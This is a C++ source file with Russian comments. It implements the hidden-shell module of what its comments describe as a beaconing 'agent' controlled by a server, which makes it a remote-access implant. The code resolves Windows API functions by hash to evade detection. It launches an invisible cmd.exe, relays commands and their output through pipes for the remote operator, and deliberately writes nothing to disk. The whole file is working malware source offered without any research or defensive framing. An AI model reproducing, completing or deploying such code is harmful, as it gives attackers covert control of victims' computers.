#include "shell.h"
#include <windows.h>
#include <stdio.h>
#include "api_resolver/resolver.h"
#include "crt/vector.h"
#include "crt/mymemory.h"

// ---------------------------------------------------------------
// Диагностический лог (выключен — агент ничего не пишет на диск).
// ---------------------------------------------------------------
#define SHELL_DEBUG 0

static FILE* g_log = nullptr;
static void Dbg(const char* s) {
#if SHELL_DEBUG
    if (!g_log) {
        g_log = fopen("C:\\Users\\Public\\shell.log", "a");
        if (!g_log) g_log = fopen("shell.log", "a");
    }
    if (g_log) {
        fputs(s, g_log);
        fputs("\n", g_log);
        fflush(g_log);
    }
#else
    (void)s;
#endif
}

// ---------------------------------------------------------------
// typedef'ы (уникальные имена, чтобы не конфликтовать с resolver.h/execute.h)
// ---------------------------------------------------------------
typedef BOOL   (WINAPI* fnCreatePipe)(PHANDLE, PHANDLE, LPSECURITY_ATTRIBUTES, DWORD);
typedef BOOL   (WINAPI* fnReadFile)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef BOOL   (WINAPI* fnWriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef BOOL   (WINAPI* fnPeekNamedPipe)(HANDLE, LPVOID, DWORD, LPDWORD, LPDWORD, LPDWORD);
typedef BOOL   (WINAPI* fnCreateProcessA)(LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION);
typedef BOOL   (WINAPI* fnSetHandleInformation)(HANDLE, DWORD, DWORD);
typedef BOOL   (WINAPI* fnTerminateProcess)(HANDLE, UINT);
typedef DWORD  (WINAPI* fnWaitForSingleObject)(HANDLE, DWORD);
typedef BOOL   (WINAPI* fnCloseHandle)(HANDLE);
typedef VOID   (WINAPI* fnSleep)(DWORD);

// ---------------------------------------------------------------
// Резолв API по хэшу (один раз)
// ---------------------------------------------------------------
struct ShellApi {
    fnCreatePipe           CreatePipe;
    fnReadFile             ReadFile;
    fnWriteFile            WriteFile;
    fnPeekNamedPipe        PeekNamedPipe;
    fnCreateProcessA       CreateProcessA;
    fnSetHandleInformation SetHandleInformation;
    fnTerminateProcess     TerminateProcess;
    fnWaitForSingleObject  WaitForSingleObject;
    fnCloseHandle          CloseHandle;
    fnSleep                Sleep;
};

static ShellApi A;
static bool g_apiReady = false;

static bool ResolveShellApi() {
    if (g_apiReady) return true;

    PVOID k32 = GetModuleBaseByHash(H_KERNEL32_DLL, false);
    if (!k32) return false;

    A.CreatePipe             = (fnCreatePipe)           GetExportByHash(k32, H_CREATEPIPE);
    A.ReadFile               = (fnReadFile)             GetExportByHash(k32, H_READFILE);
    A.WriteFile              = (fnWriteFile)            GetExportByHash(k32, H_WRITEFILE);
    A.PeekNamedPipe          = (fnPeekNamedPipe)        GetExportByHash(k32, H_PEEKNAMEDPIPE);
    A.CreateProcessA         = (fnCreateProcessA)       GetExportByHash(k32, H_CREATEPROCESSA);
    A.SetHandleInformation   = (fnSetHandleInformation) GetExportByHash(k32, H_SETHANDLEINFORMATION);
    A.TerminateProcess       = (fnTerminateProcess)     GetExportByHash(k32, H_TERMINATEPROCESS);
    A.WaitForSingleObject    = (fnWaitForSingleObject)  GetExportByHash(k32, H_WAITFORSINGLEOBJECT);
    A.CloseHandle            = (fnCloseHandle)          GetExportByHash(k32, H_CLOSEHANDLE);
    A.Sleep                  = (fnSleep)                GetExportByHash(k32, H_SLEEP);

    if (!A.CreatePipe || !A.ReadFile || !A.WriteFile || !A.PeekNamedPipe ||
        !A.CreateProcessA || !A.SetHandleInformation || !A.TerminateProcess ||
        !A.WaitForSingleObject || !A.CloseHandle || !A.Sleep)
        return false;

    g_apiReady = true;
    return true;
}

// ---------------------------------------------------------------
// Маркер-промпт: задаём cmd.exe фиксированный промпт и детектим по нему
// конец команды (не полагаясь на тайминги — медленные команды выдают
// вывод с паузами).
// ---------------------------------------------------------------
#define PROMPT_MARKER "__EOL__>"
#define PROMPT_MARKER_LEN 8

static usize StrLen(const char* s) {
    usize n = 0;
    while (s[n]) n++;
    return n;
}

static bool EndsWith(const MyString& s, const char* suffix) {
    usize slen = StrLen(suffix);
    if (s.size() < slen) return false;
    for (usize i = 0; i < slen; i++) {
        if (s[s.size() - slen + i] != suffix[i]) return false;
    }
    return true;
}

// ---------------------------------------------------------------
// Состояние шелла (глобальное — процесс живёт между циклами бикона).
// Без потока-читателя: вывод читается синхронно в ShellRead.
// ---------------------------------------------------------------
static HANDLE g_shellProc    = NULL;   // процесс cmd.exe
static HANDLE g_shellInWrite = NULL;   // пишем команды сюда (stdin ребёнка)
static HANDLE g_shellOutRead = NULL;   // читаем вывод отсюда (stdout ребёнка)

// ---------------------------------------------------------------
bool ShellStart() {
    Dbg("ShellStart: enter");
    if (!ResolveShellApi()) { Dbg("ShellStart: api resolve FAILED"); return false; }
    Dbg("ShellStart: api ok");
    if (g_shellProc) { Dbg("ShellStart: already running"); return false; }

    SECURITY_ATTRIBUTES sa;
    sa.nLength              = sizeof(sa);
    sa.bInheritHandle       = TRUE;
    sa.lpSecurityDescriptor = NULL;

    HANDLE inRead = NULL, inWrite = NULL, outRead = NULL, outWrite = NULL;

    if (!A.CreatePipe(&inRead, &inWrite, &sa, 0)) { Dbg("ShellStart: CreatePipe(in) FAILED"); return false; }
    if (!A.CreatePipe(&outRead, &outWrite, &sa, 0)) {
        A.CloseHandle(inRead);
        A.CloseHandle(inWrite);
        Dbg("ShellStart: CreatePipe(out) FAILED");
        return false;
    }
    Dbg("ShellStart: pipes ok");

    // дочерние концы остаются наследуемыми, родительские — нет
    A.SetHandleInformation(inWrite, HANDLE_FLAG_INHERIT, 0);
    A.SetHandleInformation(outRead, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOA si = { 0 };
    si.cb          = sizeof(si);
    si.dwFlags     = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.hStdInput   = inRead;
    si.hStdOutput  = outWrite;
    si.hStdError   = outWrite;        // stderr -> stdout
    si.wShowWindow = SW_HIDE;

    PROCESS_INFORMATION pi = { 0 };

    char cmdline[] = "cmd.exe";
    if (!A.CreateProcessA(NULL, cmdline, NULL, NULL, TRUE,
                          CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        Dbg("ShellStart: CreateProcessA FAILED");
        A.CloseHandle(inRead);  A.CloseHandle(inWrite);
        A.CloseHandle(outRead); A.CloseHandle(outWrite);
        return false;
    }
    Dbg("ShellStart: process created");

    // дочерние концы в родителе больше не нужны
    A.CloseHandle(inRead);
    A.CloseHandle(outWrite);
    A.CloseHandle(pi.hThread);

    g_shellProc    = pi.hProcess;
    g_shellInWrite = inWrite;
    g_shellOutRead = outRead;

    // дать cmd.exe напечатать баннер и выкинуть его, чтобы первый exec
    // не вернул баннер вместо вывода команды
    A.Sleep(300);
    MyString banner;
    ShellRead(banner);

    // маркер-промпт: по нему сервер детектит конец команды (и блокирует ввод,
    // пока команда не завершилась)
    static const char setprompt[] = "prompt __EOL__$G\r\n";
    ShellWrite(setprompt, sizeof(setprompt) - 1);
    A.Sleep(200);
    MyString tmp;
    ShellRead(tmp);   // выкидываем эхо смены промпта

    Dbg("ShellStart: done");
    return true;
}

// ---------------------------------------------------------------
bool ShellWrite(const char* cmd, usize len) {
    if (!g_shellInWrite) { Dbg("ShellWrite: no pipe"); return false; }
    DWORD written = 0;
    BOOL ok = A.WriteFile(g_shellInWrite, cmd, (DWORD)len, &written, NULL);
    Dbg("ShellWrite: ok");
    return ok != 0;
}

// ---------------------------------------------------------------
// Синхронно вычитывает всё доступное из пайпа stdout и возвращает в out.
// ---------------------------------------------------------------
bool ShellRead(MyString& out) {
    if (!g_shellOutRead) { Dbg("ShellRead: no pipe"); return false; }

    char tmp[4096];
    DWORD avail = 0, n = 0;
    Vector<BYTE> acc;
    bool got = false;

    for (;;) {
        avail = 0;
        if (!A.PeekNamedPipe(g_shellOutRead, NULL, 0, NULL, &avail, NULL))
            break;   // труба порвана / нет данных
        if (avail == 0)
            break;   // пока ничего нет
        DWORD want = avail > sizeof(tmp) ? sizeof(tmp) : avail;
        if (!A.ReadFile(g_shellOutRead, tmp, want, &n, NULL))
            break;
        acc.append((const BYTE*)tmp, n);
        got = true;
    }

    if (got) {
        out = MyString((const char*)acc.data(), acc.size());
    }
    Dbg("ShellRead: done");
    return got;
}

// ---------------------------------------------------------------
// Пишет команду и читает вывод до появления маркер-промпта (конец команды).
// Не полагается на тайминги: медленные команды (powershell, systeminfo)
// выдают вывод с паузами — читаем, пока не увидим маркер.
// ---------------------------------------------------------------
bool ShellExec(const char* cmd, usize len, MyString& out) {
    if (!g_shellInWrite) return false;
    if (!ResolveShellApi()) return false;

    if (!ShellWrite(cmd, len)) return false;

    for (int i = 0; i < 300; i++) {   // 300 * 200ms = 60s максимум
        A.Sleep(200);
        MyString chunk;
        if (ShellRead(chunk)) {
            out.append(chunk);
            if (EndsWith(out, PROMPT_MARKER)) break;
        }
    }

    // убираем маркер-промпт из хвоста вывода
    usize olen = out.size();
    if (olen >= PROMPT_MARKER_LEN && EndsWith(out, PROMPT_MARKER)) {
        olen -= PROMPT_MARKER_LEN;
        while (olen > 0 && (out[olen - 1] == '\r' || out[olen - 1] == '\n')) olen--;
        out = MyString(out.c_str(), olen);
    }

    Dbg("ShellExec: done");
    return !out.empty();
}

// ---------------------------------------------------------------
bool ShellIsRunning() {
    if (!g_shellProc) return false;
    return A.WaitForSingleObject(g_shellProc, 0) != WAIT_OBJECT_0;
}

// ---------------------------------------------------------------
void ShellStop() {
    Dbg("ShellStop: enter");
    if (!g_shellProc) { Dbg("ShellStop: nothing running"); return; }

    A.TerminateProcess(g_shellProc, 0);
    A.CloseHandle(g_shellProc);
    g_shellProc = NULL;

    if (g_shellInWrite) { A.CloseHandle(g_shellInWrite); g_shellInWrite = NULL; }
    if (g_shellOutRead) { A.CloseHandle(g_shellOutRead); g_shellOutRead = NULL; }
    Dbg("ShellStop: done");
}
